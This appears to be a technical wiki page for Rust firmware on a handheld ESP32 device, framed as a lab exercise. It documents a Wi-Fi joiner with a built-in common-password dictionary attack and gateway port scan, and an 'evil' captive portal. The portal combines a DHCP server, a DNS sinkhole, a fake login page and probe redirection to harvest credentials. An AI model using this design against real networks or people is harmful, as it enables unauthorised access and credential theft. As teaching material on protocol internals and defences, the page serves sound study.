# LAN Scan and Captive Portal

Two complementary network-reconnaissance tools in the [[Hacking Suite Overview]]: **LAN Scan** joins an existing Wi-Fi network, obtains a DHCP lease, and port-scans the gateway; **Evil / Captive Portal** opens the Cardputer as an access point and harvests credentials from anyone who connects to it. Both run without an operating system or heap allocator — every buffer is on the stack, and the TCP/IP stack is [smoltcp](https://github.com/smoltcp-rs/smoltcp), a no_std network library that operates on raw Ethernet frames.

Source files:
- `src/radio/netscan.rs` — LAN Scan logic
- `src/radio/portal.rs` — Captive Portal servers + the shared `WifiPhy` adapter
- `src/radio/mod.rs` — `Radio::run_netscan` and `Radio::run_portal` entry points (the public API that wires the above into the radio peripheral)
- `src/radio/http.rs` — reusable HTTP/1.0 client used for banner grabbing

---

## Table of Contents

1. [Shared smoltcp PHY Adapter](#shared-smoltcp-phy-adapter)
2. [LAN Scan](#lan-scan)
   - [DHCP Lease Acquisition](#dhcp-lease-acquisition)
   - [TCP Connect Scanning](#tcp-connect-scanning)
   - [HTTP Banner Grabbing](#http-banner-grabbing)
   - [Online Password Ladder](#online-password-ladder)
   - [NetResult Structure](#netresult-structure)
3. [Evil / Captive Portal](#evil--captive-portal)
   - [SoftAP Setup](#softap-setup)
   - [Hand-rolled DHCP Server](#hand-rolled-dhcp-server)
   - [DNS Hijack (DNS Sinkhole)](#dns-hijack-dns-sinkhole)
   - [HTTP Credential Capture](#http-credential-capture)
   - [Captive Portal Detection Evasion](#captive-portal-detection-evasion)
   - [Stats Structure](#stats-structure)
4. [Runtime Flow Comparison](#runtime-flow-comparison)
5. [Security and Educational Context](#security-and-educational-context)
6. [References](#references)

---

## Shared smoltcp PHY Adapter

Both tools drive the same networking library — smoltcp — but over different Wi-Fi roles (Station for LAN Scan, Access Point for the Portal). smoltcp's API is generic over a `Device` trait that provides raw Ethernet frame transmit/receive tokens. esp-radio exposes frames via `WifiInterface::receive()` and `WifiInterface::transmit()`, which return borrowed token types `WifiRxToken` / `WifiTxToken`.

`portal.rs` defines `WifiPhy`, `RxTok`, and `TxTok` (re-used by `netscan.rs` via `crate::radio::portal::WifiPhy`):

```rust
pub(crate) struct WifiPhy {
    iface: WifiIface<'static>,
}
impl Device for WifiPhy {
    type RxToken<'a> = RxTok where Self: 'a;
    type TxToken<'a> = TxTok where Self: 'a;
    fn receive(&mut self, _t: SmolInstant) -> Option<(RxTok, TxTok)> {
        self.iface.receive().map(|(r, t)| (RxTok(r), TxTok(t)))
    }
    fn transmit(&mut self, _t: SmolInstant) -> Option<TxTok> {
        self.iface.transmit().map(TxTok)
    }
    fn capabilities(&self) -> DeviceCapabilities {
        let mut c = DeviceCapabilities::default();
        c.medium = Medium::Ethernet;
        c.max_transmission_unit = MTU;  // 1492 bytes
        c
    }
}
```

The MTU is fixed at **1492 bytes** — deliberately below Ethernet's standard 1500 — because esp-radio's TX path copies each frame into a statically sized `[u8; MTU]` slice and panics on an overrun. Smoltcp segments TCP data to fit this MTU, so no fragmentation is needed above this layer.

`WifiIface<'static>` is `Copy` (it is a `PhantomData` wrapper plus a small discriminant); both modules take ownership of the iface value so they can pass it to smoltcp as `&mut device` in `iface.poll(...)` without a borrow conflict.

---

## LAN Scan

**Entry point:** `Radio::run_netscan(ssid, known, tick)` in `src/radio/mod.rs`

The `known` parameter is an `Option<&str>`:
- `Some("")` — join as an open network (no authentication)
- `Some(password)` — join with a known WPA2 passphrase
- `None` — run the online common-password ladder (see [Online Password Ladder](#online-password-ladder)) before joining

On success, `run_netscan` calls `netscan::scan(sta_iface, mac, tick)` with the already-associated station interface and returns `Ok(NetResult)`. On failure it returns `Err(&'static str)` with a specific human-readable reason.

The scan is entirely one-shot and blocking: no async executor is involved after association. smoltcp is polled in a tight `loop { iface.poll(...); ... }`.

### DHCP Lease Acquisition

#### Protocol background

[DHCP (Dynamic Host Configuration Protocol)](https://www.rfc-editor.org/rfc/rfc2131) is defined in [RFC 2131](https://www.rfc-editor.org/rfc/rfc2131). It is a client-server protocol layered over UDP. The client broadcasts on port **68** (source) → **67** (destination). The exchange has four messages:

| Step | Message      | Direction        | Purpose                                  |
|------|--------------|------------------|------------------------------------------|
| 1    | DHCPDISCOVER | Client broadcast | "I need an address"                      |
| 2    | DHCPOFFER    | Server → client  | "Here is `yiaddr`, lease time, options"  |
| 3    | DHCPREQUEST  | Client broadcast | "I accept `yiaddr` from server `X`"      |
| 4    | DHCPACK      | Server → client  | "Confirmed; here are all options"        |

Options of interest here: subnet mask (code 1), router/gateway (code 3), DNS server (code 6), lease time (code 51), server identifier (code 54). Options are encoded in TLV format (Type, Length, Value) terminated by code 255.

#### Implementation

smoltcp ships a `dhcpv4::Socket` that implements the client side of the four-way exchange. In `netscan::scan`:

```rust
let dhcp_h = sockets.add(dhcpv4::Socket::new());
// poll loop:
iface.poll(now(), &mut device, &mut sockets);
if let Some(dhcpv4::Event::Configured(c)) = sockets.get_mut::<dhcpv4::Socket>(dhcp_h).poll() {
    iface.update_ip_addrs(|a| {
        a.clear();
        let _ = a.push(IpCidr::Ipv4(c.address));
    });
    res.ip = c.address.address().octets();
    if let Some(r) = c.router {
        let _ = iface.routes_mut().add_default_ipv4_route(r);
        res.gw = r.octets();
    }
}
```

The lease phase has a **12-second hard timeout**. If no `Configured` event arrives (e.g., the router runs no DHCP server), `run_netscan` returns `res.phase = "no lease"` immediately. If the lease has no router option (`res.gw == [0,0,0,0]`), it returns `"no gateway"` — there is nothing useful to scan.

The time base is constructed from `esp_hal::time::Instant::now()` at entry, with `SmolInstant::from_millis(t0.elapsed().as_millis())` given to every `iface.poll` call. This converts monotonic hardware ticks into smoltcp's epoch-relative `Instant` type without any OS time dependency.

### TCP Connect Scanning

#### Background

TCP connect scanning is the simplest and most reliable form of port scanning. For each target port, the scanner completes (or attempts) a full [TCP three-way handshake](https://en.wikipedia.org/wiki/Transmission_Control_Protocol#Connection_establishment):

```
Scanner          Target
  |--  SYN  -->  |
  |<-- SYN-ACK-- |   port OPEN  (connection established)
  |--  ACK  -->  |
  |--  RST  -->  |   (immediately close)

  or

  |--  SYN  -->  |
  |<-- RST-ACK-- |   port CLOSED/REFUSED
  |              |

  or

  |--  SYN  -->  |
  [no response]      port FILTERED (firewall drops SYN)
```

Because a full connection is established for open ports (rather than the half-open SYN-only technique used by tools like nmap in `-sS` mode, which requires raw socket privilege), this works over any standard IP stack. smoltcp handles the state machine entirely.

#### Probed ports

`netscan.rs` defines the probe set as a fixed array constant:

```rust
pub const PORTS: [u16; 12] = [21, 22, 23, 53, 80, 139, 443, 445, 3389, 7547, 8080, 8443];
```

| Port | Service             | Why interesting on a gateway/router                           |
|------|---------------------|---------------------------------------------------------------|
| 21   | FTP                 | File transfer; sometimes open on DVRs/NAS devices             |
| 22   | SSH                 | Management shell                                              |
| 23   | Telnet              | Unencrypted management; common default-open on IoT            |
| 53   | DNS                 | Indicates the router runs a local resolver                    |
| 80   | HTTP                | Web UI; banner grabbed (see below)                            |
| 139  | NetBIOS-SSN         | Windows file sharing / SMB over NetBIOS                       |
| 443  | HTTPS               | Encrypted web UI                                              |
| 445  | Microsoft-DS (SMB)  | Direct SMB; ransomware pivot point                            |
| 3389 | RDP                 | Windows Remote Desktop                                        |
| 7547 | CWMP (TR-069)       | ISP remote management protocol; historically exploited        |
| 8080 | HTTP alternate      | Common on cameras, DVRs, cheap routers                        |
| 8443 | HTTPS alternate     | Encrypted alternate web UI                                    |

#### Timing and state logic

A single TCP socket is reused across all ports. For each port:

1. `s.abort()` resets any previous connection (sends RST if needed, moves socket to `Closed`)
2. `s.connect(cx, (gw, port), 49152 + i as u16)` opens a connection attempt; the ephemeral source port is `49152 + port_index` to ensure uniqueness
3. The inner poll loop observes the socket state:
   - `Established` → port is **open**; set `res.open[i] = true`, break
   - `Closed` after ≥ 80 ms from connect → RST received → port is **closed/refused** (TCP RST is synchronous so 80 ms is generous)
   - Still pending after **700 ms** → no response → port is **filtered** (firewall silently drops SYNs)

```rust
match st {
    tcp::State::Established => { res.open[i] = true; break; }
    tcp::State::Closed if port_start.elapsed() >= Duration::from_millis(80) => { break; }
    _ => {}
}
if port_start.elapsed() >= Duration::from_millis(700) { break; }
```

Because smoltcp drives the TCP state machine synchronously from `iface.poll`, each transition is observable on the next poll iteration with no threading or async needed.

The `tick` callback is invoked inside each inner loop, giving the UI a repaint opportunity and a way to abort mid-scan (returning `false` from `tick` stops the scan and returns the partial `NetResult`).

### HTTP Banner Grabbing

For the first open HTTP port found (port 80 or 8080), `netscan.rs` calls `crate::radio::http::http_head` to send a `GET /` request and parse the response head. The `HttpResp` struct captures:

- `status: u16` — HTTP status code (200, 401, etc.)
- `server: [u8; 48]` — the `Server:` response header value, truncated to 48 bytes
- `www_auth: [u8; 200]` — the `WWW-Authenticate:` header (for Digest realm fingerprinting — see [[Camera Tools]])

`write_banner` formats a compact one-liner into `res.banner: [u8; 48]`:
- If a `Server` header was received: `"<port> <server>"` (e.g., `"80 Hikvision-Webs"`)
- Otherwise: `"<port> http <status>"` (e.g., `"8080 http 401"`)

This banner is used downstream by [[Camera Tools]] (`camscan`) for device fingerprinting and brand classification.

### Online Password Ladder

When `known = None`, the `associate` function in `mod.rs` tries the following 18 common passwords against the target SSID before running the port scan. This is an **online dictionary attack** — each attempt requires a real WPA2 association (≈ 5 s timeout each):

```rust
const WIFI_PASSWORDS: &'static [&'static str] = &[
    "12345678", "123456789", "1234567890", "password", "11111111", "00000000",
    "123456789a", "987654321", "qwerty123", "1q2w3e4r", "11223344", "12341234",
    "admin1234", "internet", "wifi1234", "00112233", "88888888", "1234512345",
];
```

**Why re-init the controller every attempt:** esp-radio panics with error code `WIFI_STATE 0x3006` if `set_config` is called on a controller that previously had a failed connection attempt. The `assoc_once` helper therefore calls `self.deinit_wifi()` first, then calls `wifi::new()` to get a fresh controller, attempts one association with a 5-second deadline (using `embassy_futures::select` to race the connect future against a `Deadline` future), and either keeps the controller live (on success) or drops it (on failure).

The cracked password (or `""` for open networks) is stored in `NetResult::wifi_pass` and displayed in the UI. See [[WPA Cracking]] for offline PBKDF2/MIC cracking of captured handshakes.

### NetResult Structure

```rust
pub struct NetResult {
    pub got_ip: bool,
    pub ip: [u8; 4],          // our leased IP
    pub gw: [u8; 4],          // gateway (the scan target)
    pub scanned: usize,        // ports probed so far (for progress display)
    pub open: [bool; 12],      // one flag per PORTS entry
    pub phase: &'static str,   // "join" | "dhcp" | "no lease" | "scan" | "done" ...
    pub banner: [u8; 48],      // HTTP Server banner from first open web port
    pub banner_len: usize,
    pub wifi_pass: [u8; 24],   // cracked/used WPA2 passphrase
    pub wifi_pass_len: usize,
}
```

Zero allocations: all fields are fixed-size arrays on the stack. The `tick` callback receives a shared reference to the live `NetResult` so the UI can render incremental progress as ports are scanned one at a time.

---

## Evil / Captive Portal

**Entry point:** `Radio::run_portal(ssid, channel, tick)` in `src/radio/mod.rs`

The Cardputer opens an **open Wi-Fi access point** (no WPA, no password) on a configurable channel, then runs three hand-rolled protocol servers in a single synchronous poll loop until the operator presses the abort key. Any client that connects and opens a browser is presented with a fake login page; credentials are captured in `Stats` and printed to the serial console.

### SoftAP Setup

`run_portal` takes the radio through a clean-init sequence:

1. `self.deinit_ble()` — disable Bluetooth (ESP32-S3 cannot run BLE and Wi-Fi AP simultaneously in all configurations)
2. `self.deinit_wifi()` — tear down any existing station association
3. `wifi::new(w, Default::default())` — initialize the Wi-Fi peripheral
4. Build an `AccessPointConfig` with the requested SSID, channel, `AuthenticationMethod::None` (open AP), and `max_connections: 4`
5. `c.set_config(&Config::AccessPoint(ap_cfg))` — configure the hardware

The ap interface (`ifs.access_point`, an `WifiIface<'static>`) is passed to `portal::run`. The MAC address of the AP interface is read from `ap_iface.mac_address()` and passed to smoltcp's `Config::new(HardwareAddress::Ethernet(EthernetAddress(mac)))` so smoltcp generates correct Ethernet frames from the right source address.

smoltcp is configured with a static IP address for the gateway:

```rust
const GW: [u8; 4] = [192, 168, 4, 1];
const LEASE: [u8; 4] = [192, 168, 4, 100];

iface.update_ip_addrs(|a| {
    let _ = a.push(IpCidr::new(IpAddress::Ipv4(gw_ip()), 24));
});
```

All three servers — DHCP on UDP/67, DNS on UDP/53, HTTP on TCP/80 — share this one smoltcp interface and socket set.

### Hand-rolled DHCP Server

#### Why hand-rolled?

smoltcp ships a `dhcpv4::Socket` that is a **client** only. There is no server-side DHCP implementation in smoltcp. The portal therefore implements a minimal BOOTP/DHCP server from scratch using a raw `udp::Socket` bound to port 67.

#### DHCP / BOOTP packet structure

DHCP is an extension of [BOOTP (RFC 951)](https://www.rfc-editor.org/rfc/rfc951) and is fully specified in [RFC 2131](https://www.rfc-editor.org/rfc/rfc2131). The DHCP options format is in [RFC 2132](https://www.rfc-editor.org/rfc/rfc2132). A DHCP message is a fixed 236-byte BOOTP header followed by a 4-byte magic cookie and variable-length options:

```
Offset  Size  Field
0       1     op        (1=BOOTREQUEST, 2=BOOTREPLY)
1       1     htype     (1=Ethernet)
2       1     hlen      (6=MAC address length)
3       1     hops
4       4     xid       (transaction ID, echoed back)
8       2     secs
10      2     flags     (bit15=broadcast)
12      4     ciaddr    (client IP, 0 for discover)
16      4     yiaddr    (offered IP — filled by server)
20      4     siaddr    (server IP)
24      4     giaddr    (relay agent IP)
28      16    chaddr    (client hardware address)
44      192   sname     (server hostname, optional)
236     64    file      (boot filename, optional)
...     4     magic cookie (0x63 0x82 0x53 0x63)
...     var   options   (TLV-encoded, terminated by 0xFF)
```

#### dhcp_parse

```rust
fn dhcp_parse(buf: &[u8]) -> Option<(u8, [u8; 4], [u8; 2], [u8; 16])> {
    if buf.len() < 240 || buf[0] != 1 || buf[236..240] != DHCP_MAGIC {
        return None;
    }
    // extracts xid, flags, chaddr, and option 53 (message type)
    ...
}
```

The parser validates: minimum length (240 bytes), `op == 1` (BOOTREQUEST), and magic cookie `0x63825363`. It then walks the options TLV list looking for option 53 (DHCP Message Type). Message type 1 = DHCPDISCOVER, type 3 = DHCPREQUEST.

#### dhcp_build

`dhcp_build` constructs either a DHCPOFFER (type 2) or DHCPACK (type 5) response:

```rust
out[16..20].copy_from_slice(&LEASE);  // yiaddr = 192.168.4.100
out[20..24].copy_from_slice(&GW);     // siaddr = 192.168.4.1
out[28..44].copy_from_slice(&chaddr); // echo client MAC
// Options appended:
// 53 = msg_type (OFFER or ACK)
// 54 = server identifier (GW)
// 51 = lease time = 3600 s (1 hour)
// 1  = subnet mask = 255.255.255.0
// 3  = router = GW
// 6  = DNS = GW          ← DNS hijack starts here
// 255 = end
```

Critically, **options 3 and 6 both point to the portal gateway IP** (`192.168.4.1`). This tells the client: "use me as your router AND your DNS server." Every subsequent DNS query from the client will go to the portal.

The server does not implement a lease database. All clients receive the same fixed lease address `192.168.4.100`. This is intentional: the portal is designed for single-victim scenarios (e.g., the first person to connect) and simplicity is paramount over correctness.

Responses are broadcast to `255.255.255.255:68` (the standard DHCP reply destination when the client does not yet have an IP address and the broadcast flag is set).

### DNS Hijack (DNS Sinkhole)

#### Background

[DNS (Domain Name System)](https://en.wikipedia.org/wiki/Domain_Name_System) is specified in [RFC 1035](https://www.rfc-editor.org/rfc/rfc1035). A DNS query is a UDP datagram (typically, though TCP fallback exists) sent to port 53. The query header is 12 bytes:

```
Offset  Bits  Field
0       16    ID       (transaction ID, echoed in response)
2       16    Flags    (QR, Opcode, AA, TC, RD, RA, Z, RCODE)
4       16    QDCOUNT  (number of questions)
6       16    ANCOUNT  (number of answers)
8       16    NSCOUNT  (number of authority records)
10      16    ARCOUNT  (number of additional records)
```

The question section follows: a QNAME (series of length-prefixed labels, zero-terminated), a QTYPE (2 bytes, 1 = A record for IPv4), and a QCLASS (2 bytes, 1 = IN for Internet).

An answer resource record consists of: NAME (often a pointer `0xC00C` back to the question QNAME to save space), TYPE, CLASS, TTL (4 bytes), RDLENGTH, RDATA.

#### dns_build

```rust
fn dns_build(query: &[u8], out: &mut [u8]) -> usize {
    // validate: at least a 12-byte header, at least one question
    // walk QNAME to find end of question section
    // copy the entire question section verbatim into the response
    // set response flags: QR=1 (response), RA=1, RCODE=0 (no error)
    // append a single A record answer:
    let ans: [u8; 16] = [
        0xC0, 0x0C,             // NAME: pointer to offset 12 (the question QNAME)
        0x00, 0x01,             // TYPE: A
        0x00, 0x01,             // CLASS: IN
        0x00, 0x00, 0x00, 0x3C, // TTL: 60 seconds
        0x00, 0x04,             // RDLENGTH: 4 bytes
        GW[0], GW[1], GW[2], GW[3], // RDATA: 192.168.4.1
    ];
}
```

**Every A query for any domain** receives the same response: "the IP is `192.168.4.1`." This is a complete DNS sinkhole. Whether the victim's device queries `google.com`, `apple.com`, `captive.apple.com`, or `cnn.com`, the answer is always the portal gateway. Since the DHCP lease told the client to use `192.168.4.1` as its DNS resolver, no query ever reaches the internet.

The TTL is set to 60 seconds (0x3C) rather than a longer value. A shorter TTL means the victim's OS will re-query sooner, which matters less here than in production DNS but keeps the implementation honest. AAAA (IPv6) queries are also answered with the same structure, causing a fallback to the IPv4 A response (ANCOUNT=1, the A record). In practice most embedded and mobile clients prefer IPv4 on small private subnets.

### HTTP Credential Capture

#### Login page

The login page is a compile-time `&'static [u8]` constant:

```rust
const LOGIN_PAGE: &[u8] = b"HTTP/1.0 200 OK\r\n\
Content-Type: text/html\r\nConnection: close\r\nCache-Control: no-cache\r\n\r\n\
<!doctype html><html>...
<form method=POST action=/>
<input name=user placeholder=\"Email or username\">
<input name=pass type=password placeholder=Password>
<button type=submit>Connect</button>
</form>...";
```

It is styled as a generic "Network Login" page on a dark background with a yellow connect button — visually neutral and plausible as an ISP or hotel portal. The form submits via `POST /` with `Content-Type: application/x-www-form-urlencoded`.

#### POST parsing

The HTTP service in `portal.rs` runs on a single smoltcp `tcp::Socket` (4 KB RX + 4 KB TX buffers). `http_service` re-listens on port 80 whenever the socket is not open:

```rust
fn http_service(sock: &mut tcp::Socket, stats: &mut Stats) {
    if !sock.is_open() { let _ = sock.listen(80); return; }
    if sock.can_recv() {
        let mut buf = [0u8; 2048];
        let n = sock.recv_slice(&mut buf).unwrap_or(0);
        if n > 0 {
            let resp = http_handle(&buf[..n], stats);
            if sock.can_send() { let _ = sock.send_slice(resp); }
            sock.close();
        }
    }
    if sock.state() == tcp::State::CloseWait { sock.close(); }
}
```

`http_handle` parses the request line to determine `is_post` and extract the `path`. On POST requests, it finds the blank line (`\r\n\r\n`) separating the headers from the body, then calls `form_field` for both `"user"` and `"pass"`:

```rust
fn form_field(body: &[u8], key: &str, out: &mut [u8]) -> usize {
    // walks key=value&key=value... pairs
    // finds the matching key, calls url_decode on the value
}
```

`url_decode` handles `+` → space and `%XX` percent-encoding — both required by [RFC 1866](https://www.rfc-editor.org/rfc/rfc1866) (HTML forms) and [RFC 3986](https://www.rfc-editor.org/rfc/rfc3986) (URI encoding). Special characters in passwords (e.g., `@`, `!`, spaces) are percent-encoded by the browser before transmission.

Captured credentials are written into `stats.user` and `stats.pass` (48-byte fixed arrays), increments `stats.creds`, and printed to the serial console:

```
[PORTAL] CAPTURED cred  user="victim@example.com"  pass="hunter2"
```

The victim's browser receives `DONE_PAGE` — a "Connecting..." splash — to appear credible while the operator reads the captured credentials on the Cardputer display.

### Captive Portal Detection Evasion

Modern operating systems automatically detect captive portals by making HTTP probes to known URLs at boot or on association. If these probes return the expected content, the OS considers internet access to be working and does not show the portal. If they return anything else, the OS pops up a browser window (the "captive portal" notification) pointing to the redirect URL — which is exactly what we want.

The probe URLs checked by `is_probe`:

```rust
const PROBES: [&str; 8] = [
    "/generate_204",          // Android / Google
    "/gen_204",               // older Android
    "/hotspot-detect.html",   // Apple iOS / macOS
    "/library/test/success.html", // older Apple
    "/ncsi.txt",              // Windows NCSI (Network Connectivity Status Indicator)
    "/connecttest.txt",       // Windows 8+
    "/redirect",              // some ISP portals
    "/success.txt",           // miscellaneous
];
```

For any of these probe URLs, the server returns:

```
HTTP/1.0 302 Found
Location: http://192.168.4.1/
Connection: close
Content-Length: 0
```

This tells the OS: "you are behind a captive portal, go to `http://192.168.4.1/` to authenticate." The OS then opens the login page automatically — on iOS this is the mini-browser "captive portal assistant," on Android it is a system notification that opens Chrome to the redirect target. The victim sees a login page without having to open a browser manually.

This behaviour is specified in no formal RFC (the IETF Captive Portal working group produced [RFC 8910](https://www.rfc-editor.org/rfc/rfc8910) and [RFC 8952](https://www.rfc-editor.org/rfc/rfc8952) as more structured alternatives), but the probe-and-redirect mechanism is a de-facto industry standard. The probe paths above are empirically determined from [Apple's CaptiveNetwork framework](https://developer.apple.com/library/archive/samplecode/CaptiveNetwork/Introduction/Intro.html), [Android's ConnectivityManager](https://android.googlesource.com/platform/frameworks/base/+/refs/heads/master/services/core/java/com/android/server/connectivity/NetworkMonitor.java), and [Windows NCSI](https://docs.microsoft.com/en-us/troubleshoot/windows-client/networking/internet-explorer-edge-open-connect-corporate-public-network).

### Stats Structure

```rust
pub struct Stats {
    pub dhcp: u32,       // number of DHCP OFFER/ACK responses sent
    pub dns: u32,        // number of DNS responses sent
    pub http: u32,       // number of HTTP requests handled
    pub creds: u32,      // number of credential sets captured
    pub user: [u8; 48],  // most recently captured username (URL-decoded)
    pub user_len: usize,
    pub pass: [u8; 48],  // most recently captured password (URL-decoded)
    pub pass_len: usize,
}
```

The UI (rendered by `hacking.rs` / `apps/hacking/`) displays these counters live, refreshed every 120 ms via the `tick` callback. When `creds > 0`, the captured username and password are shown on screen. Only the most recently captured credential pair is retained in the fixed-size buffers; earlier captures are overwritten.

---

## Runtime Flow Comparison

```
LAN Scan                              Evil Portal
─────────────────────────────────     ───────────────────────────────────
Radio::run_netscan(ssid, known, tick) Radio::run_portal(ssid, channel, tick)
  │                                     │
  ├─ associate() / password ladder       ├─ wifi::new() + AccessPointConfig (open)
  │    └─ assoc_once() × N              ├─ iface.update_ip_addrs(GW = 192.168.4.1/24)
  │                                     │
  ├─ netscan::scan(sta_iface, mac, tick) └─ portal::run(ap_iface, mac, tick)
  │    ├─ WifiPhy::new(sta)                   ├─ WifiPhy::new(ap)
  │    ├─ DHCP client phase (≤12 s)           ├─ DHCP server on UDP:67
  │    │    smoltcp dhcpv4::Socket            ├─ DNS sinkhole on UDP:53
  │    ├─ TCP connect-scan × 12 ports         ├─ HTTP server on TCP:80
  │    │    700 ms timeout per port           │    ├─ GET / → LOGIN_PAGE
  │    └─ HTTP banner grab on 80/8080         │    ├─ POST / → parse creds + DONE_PAGE
  │         http::http_head(...)              │    └─ probes → REDIRECT (302)
  └─ deinit_wifi()                           └─ loop until tick() == false
                                              deinit_wifi()
```

---

## Security and Educational Context

These tools are built around a CCTV lab scenario: students must identify which of several Wi-Fi networks hosts the CCTV system, assess the router's attack surface, and understand how captive portals work from the inside. Capturing credentials from their own test devices in a controlled lab setting demonstrates the mechanics of social-engineering attacks at the protocol level.

**LAN Scan** makes explicit what happens when a device joins a network: a DHCP server hands out not just an IP but the identity of the router (the primary attack surface) and the DNS resolver (another control point). Port scanning the gateway reveals services that an attacker — or a defender auditing their network — should know about. Ports 7547 (CWMP/TR-069) and 445 (SMB) have historically been major vectors for router exploits and worm propagation.

**Evil Portal** demonstrates that open Wi-Fi networks provide zero confidentiality. Any device that connects receives DNS and default-route configuration from the access point operator. This is the same mechanism used by hotel portals, conference Wi-Fi, and coffee shop networks — legitimate and malicious alike. Understanding the DHCP option injection, DNS sinkhole, and captive portal detection mechanism at the byte level is prerequisite knowledge for designing defenses (certificate pinning, DNS-over-HTTPS, WPA2/3 Enterprise, 802.1X).

For WPA2 offline cracking after capturing a handshake, see [[WPA Cracking]]. For scanning the local network for cameras once joined, see [[Camera Tools]]. For wardriving and PMKID capture, see [[WiFi Recon and Spam]].

---

## References

- [RFC 2131 — Dynamic Host Configuration Protocol](https://www.rfc-editor.org/rfc/rfc2131) — the DHCP specification including the four-message exchange, packet format, and option handling.
- [RFC 2132 — DHCP Options and BOOTP Vendor Extensions](https://www.rfc-editor.org/rfc/rfc2132) — defines all standard DHCP options including subnet mask (1), router (3), DNS server (6), lease time (51), server identifier (54).
- [RFC 951 — Bootstrap Protocol (BOOTP)](https://www.rfc-editor.org/rfc/rfc951) — the predecessor to DHCP; defines the fixed 236-byte header and UDP port numbers 67/68.
- [RFC 1035 — Domain Names — Implementation and Specification](https://www.rfc-editor.org/rfc/rfc1035) — the DNS wire format: header, question section, resource record structure, label encoding, pointer compression (`0xC0xx`).
- [RFC 3986 — Uniform Resource Identifier (URI): Generic Syntax](https://www.rfc-editor.org/rfc/rfc3986) — defines percent-encoding (`%XX`) used in HTML form submissions.
- [RFC 1866 — Hypertext Markup Language - 2.0](https://www.rfc-editor.org/rfc/rfc1866) — specifies `application/x-www-form-urlencoded` encoding including `+` for space.
- [RFC 8910 — Captive-Portal Identification in DHCP and Router Advertisements](https://www.rfc-editor.org/rfc/rfc8910) — the IETF's structured alternative to probe-and-redirect; explains the problem space.
- [RFC 8952 — Captive Portal Architecture](https://www.rfc-editor.org/rfc/rfc8952) — the IETF captive portal architecture overview.
- [Wikipedia — TCP three-way handshake](https://en.wikipedia.org/wiki/Transmission_Control_Protocol#Connection_establishment) — description of SYN/SYN-ACK/ACK.
- [Wikipedia — Port scanner](https://en.wikipedia.org/wiki/Port_scanner) — survey of connect scan, SYN scan, and other techniques.
- [Wikipedia — Domain Name System](https://en.wikipedia.org/wiki/Domain_Name_System) — DNS overview, resource record types, A record format.
- [Wikipedia — Captive portal](https://en.wikipedia.org/wiki/Captive_portal) — captive portal mechanism and detection techniques.
- [smoltcp — no_std TCP/IP stack](https://github.com/smoltcp-rs/smoltcp) — the networking library used throughout this firmware; implements Ethernet, IPv4, TCP, UDP, and DHCPv4 client.
- [ESP32-S3 Technical Reference Manual](https://www.espressif.com/sites/default/files/documentation/esp32-s3_technical_reference_manual_en.pdf) — Espressif datasheet covering the Wi-Fi MAC, SoftAP and Station mode operation, and hardware MTU constraints relevant to the 1492-byte MTU choice.
- [esp-radio 0.18](https://github.com/esp-rs/esp-hal) — the bare-metal Wi-Fi/BLE driver; provides `WifiRxToken`, `WifiTxToken`, `AccessPointConfig`, and the raw frame interface wrapped by `WifiPhy`.
